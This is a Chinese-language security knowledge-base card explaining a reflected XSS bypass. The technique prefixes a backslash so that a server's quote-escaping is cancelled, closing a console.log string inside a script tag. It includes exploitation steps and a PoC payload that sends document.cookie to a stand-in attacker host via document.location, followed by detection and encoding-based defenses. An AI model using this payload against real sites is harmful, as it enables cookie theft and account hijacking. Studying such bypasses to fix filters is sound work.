---
id: web-generic-xss-js-string-backslash-escape-escape-quote
title: JS 字符串上下文单引号被服务端用反斜杠转义：payload 前置一个 \ 与转义符组成 \\ 吃掉转义，闭合 console.log 字符串执行 XSS
type: scenario
domain: web
path: web/generic/xss
technique: js-string-quote-backslash-escape-escape
tags:
- xss
- js-string
- backslash
- escape-bypass
- filter-bypass
- script-context
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-17'
updated: '2026-12-18'
verification:
  verified_by: V1361
  verified_at: '2026-12-18T14:08:14+08:00'
  notes: 已对照原文与图 36-39 核对：view-source 为 <script>console.log('XSS')</script>；?q=1');alert(1);// 被转义成 \' 不闭合（图 37 显示 console.log('1\');alert(1);//')）；?q=1\');alert(1);// 成功弹窗（图 38），随后加 document.location 模板串外带并在图 39 Referer 中确认为 \' 形式；卡片与原文一致。未验证点：未实测。原文无受影响版本声明，未设 versions；无竞赛或题目名与来源信息。
url: /docs/web/generic/xss/web-generic-xss-js-string-backslash-escape-escape-quote/
draft: false
kb_aliases:
- 反斜杠吃掉转义 XSS
- 单引号转义 双反斜杠 闭合
- console.log 字符串注入
- 反斜杠转义绕过
- JS 字符串 引号闭合 XSS
- backslash escape escape
---

## 一句话结论

反射点位于 `<script>console.log('XSS')</script>` 的 JS 单引号字符串里，服务端对 `'` 做“前加反斜杠”的转义（`'` → `\'`）；在 payload 的引号前再写一个 `\`：`1\');document.location=\`http://attacker/?${document.cookie}\`;//`，服务端拼出 `1\');` → 实际是 `1\\');`——JS 里 `\\` 是转义后的字面反斜杠，后面的 `'` 不再被转义而是真正结束字符串，`);` 闭合 console.log 调用，注入的 `document.location=...` 执行，`//` 注释掉残余。

## 原理

- **JS 字符串转义规则**：反斜杠转义下一个字符；`\\` 表示一个字面反斜杠、`\'` 表示一个字面单引号。
- **服务端只做“单引号前补 `\`”**：`'` → `\'`。若 payload 在引号前自带一个 `\`，拼起来就是 `\\'`——解析为「转义反斜杠」+「未转义单引号」，字符串在此闭合（原文“在单引号前面再加一个 `\` 吃掉它”）。
- **闭合后**：`1\\');document.location=...;//` 中的 `);` 关闭 `console.log(` 调用；`document.location=...` 是下一条语句（原文用模板串拼 `http://attacker/?${document.cookie}`）；`//` 注释掉原代码剩余的 `')`。
- **原文验证**：view-source 为 `<script>console.log('XSS')</script>`；直接 `1');alert(1);//` 的 `'` 被转义成 `\'` 不闭合（无弹窗）；`1\');alert(1);//` 成功弹窗，随后换 `document.location` 外带。

## 触发条件

- 反射内容落在 `<script>` 内单/双引号 JS 字符串中（本例 `console.log('...')`）。
- 服务端只做“引号前加反斜杠”的转义（未把 `\` 自身先转义、未删 `);` 等）。
- 页面未被 CSP 阻止内联脚本（或可换外链执行）。
- 上下文是单引号则 payload 配 `'`；双引号同理换 `"`。

## 利用步骤

1. view-source 确认上下文 `<script>console.log('XSS')</script>`。
2. 发 `?q=1');alert(1);//` 观察 alert 不弹（响应里 `'` 被转成 `\'`）。
3. 发 `?q=1\');alert(1);//`（引号前加 `\`）→ alert(1) 弹出。
4. 换外带载荷：`?q=1\');document.location=\`http://attacker/?${document.cookie}\`;//` → 攻击者收到 Cookie 请求。

## PoC

```text
# 源码上下文
<script>console.log('XSS')</script>

# payload
1\');document.location=`http://attacker.example/?${document.cookie}`;//

# 服务端“单引号→\'”转义后的实际脚本
<script>console.log('1\\');document.location=`http://attacker.example/?${document.cookie}`;//')</script>
```

## 变体与关联

- **同类“服务端转义被吃掉/反转”**：[[web-generic-xss-keyword-concat-comment-tag-priority]]（含反斜杠吞引号）、[[web-generic-sqli-hql-backslash-quote-doubling-bypass]]（SQL 语境同思路）。
- **若服务端把 `\` 也转义成 `\\` 或删引号**：可试 `</script>` 跳出（若未过滤）、反引号模板串闭合等。
- **变体**：双引号字符串同理（`\"`）；`console.log` 可换任意 JS 字符串汇点；`//` 可换 `/*`（需配 `*/` 收尾）。
- **边界**：若服务端用 `htmlspecialchars`/JSON 编码（同时转义 `\` 与引号）则无效；若 `'` 也被删则须换法。

## 检测与防御

- 检测：响应中反射字符串出现 `\\'` 等形态；WAF 对 `\'` 后接 `);` / `//` 的模式告警。
- 防御：把可控数据放入 JS 字符串时用 `json_encode`/上下文感知编码（同时转义 `\` 与引号：`\`→`\\`、`'`→`\'`）；把 `<` 转义防 `</script>`；CSP 限制内联。
- 审计：找出“单引号前加反斜杠”式自研过滤代码；HTML/JS 上下文中应使用匹配的编码器而非简单加斜杠。
